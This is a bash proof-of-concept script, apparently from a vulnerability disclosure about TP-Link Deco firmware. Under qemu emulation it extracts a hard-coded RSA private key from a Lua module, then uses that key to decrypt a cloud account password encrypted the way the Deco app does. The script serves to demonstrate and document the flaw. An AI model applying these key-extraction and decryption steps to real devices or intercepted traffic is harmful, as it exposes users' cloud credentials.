#!/usr/bin/env bash
# PoC, user-mode level (qemu-aarch64): the firmware's own tools only.
#
#   1. extract the TMP RSA private key from the (byte-compiled) Lua module
#   2. validate it with the firmware's own openssl 1.0.2d
#   3. encrypt a secret the way the Deco app does (RSA/PKCS#1 v1.5 + base64)
#      with the matching public key
#   4. decrypt it (a) offline with the firmware's openssl and the extracted key
#                  (b) by calling the firmware's own tmp_handle_string()
#
# Usage: bash poc_l2_usermode.sh <vendor rootfs dir> <out dir>
# Nothing in <vendor rootfs dir> is modified; all output goes to <out dir>.
# Optional: REUSE_CT=1 keeps an existing <out dir>/ct.bin instead of encrypting anew.
# Note: in step 4b the forked `/bin/sh -c "openssl ..."` child is executed by the host
# (no binfmt_misc), i.e. with the host openssl; steps 2/3/4a and the full-system run
# (poc/emu/) use the firmware's own binaries exclusively.
set -euo pipefail
RF=$(realpath "$1"); OUT=$(realpath -s "$2"); HERE=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$OUT/etc"; cd "$OUT"          # etc/ exists because the module writes etc/tmp_private_key.pem relative to cwd
MOD=$RF/usr/lib/lua/luci/model/tmp_decrypt.lua
OSSL="qemu-aarch64 -L $RF $RF/usr/bin/openssl"

echo "## 1. extract the key from the firmware (attacker needs only the public firmware image)"
python3 -I "$HERE/extract_key.py" "$MOD" tmp_private_key.pem

echo; echo "## 2. validate with the firmware's own openssl"
$OSSL version
$OSSL rsa -in tmp_private_key.pem -check -noout
$OSSL rsa -in tmp_private_key.pem -noout -text > key_text.txt 2>/dev/null; head -1 key_text.txt; grep -m1 -E "^(public|private)Exponent" key_text.txt
$OSSL rsa -in tmp_private_key.pem -pubout -out tmp_public_key.pem 2>/dev/null

echo; echo "## 3. encrypt a secret the way the Deco app does (RSA/PKCS#1 v1.5, base64)"
printf 'Lab-Deco-Cloud-Pw#2024' > plain.txt
if [ "${REUSE_CT:-0}" = 1 ] && [ -s ct.bin ]; then
  echo "(REUSE_CT=1: keeping ct.bin of the previous run so all evidence shows the same blob)"
else
  $OSSL rsautl -encrypt -pubin -inkey tmp_public_key.pem -in plain.txt -out ct.bin
fi
CT=$(base64 -w0 ct.bin); echo "ciphertext (b64, as carried in cloud_account.password): $CT"
echo "$CT" > ct.b64

echo; echo "## 4a. attacker: offline decryption with the firmware's openssl + extracted key"
$OSSL rsautl -decrypt -inkey tmp_private_key.pem -in ct.bin
echo

echo; echo "## 4b. device-side: the firmware's own luci.model.tmp_decrypt.tmp_handle_string()"
cp "$HERE/poc_drv.lua" poc_drv.lua
qemu-aarch64 -L $RF \
  -E LUA_PATH='/usr/lib/lua/?.lua;/usr/lib/lua/?/init.lua' -E LUA_CPATH='/usr/lib/lua/?.so' \
  $RF/usr/bin/lua poc_drv.lua "$CT"
echo "key file after the call: $(ls -l etc/tmp_private_key.pem | awk '{print $5" bytes"}') (module truncates it)"
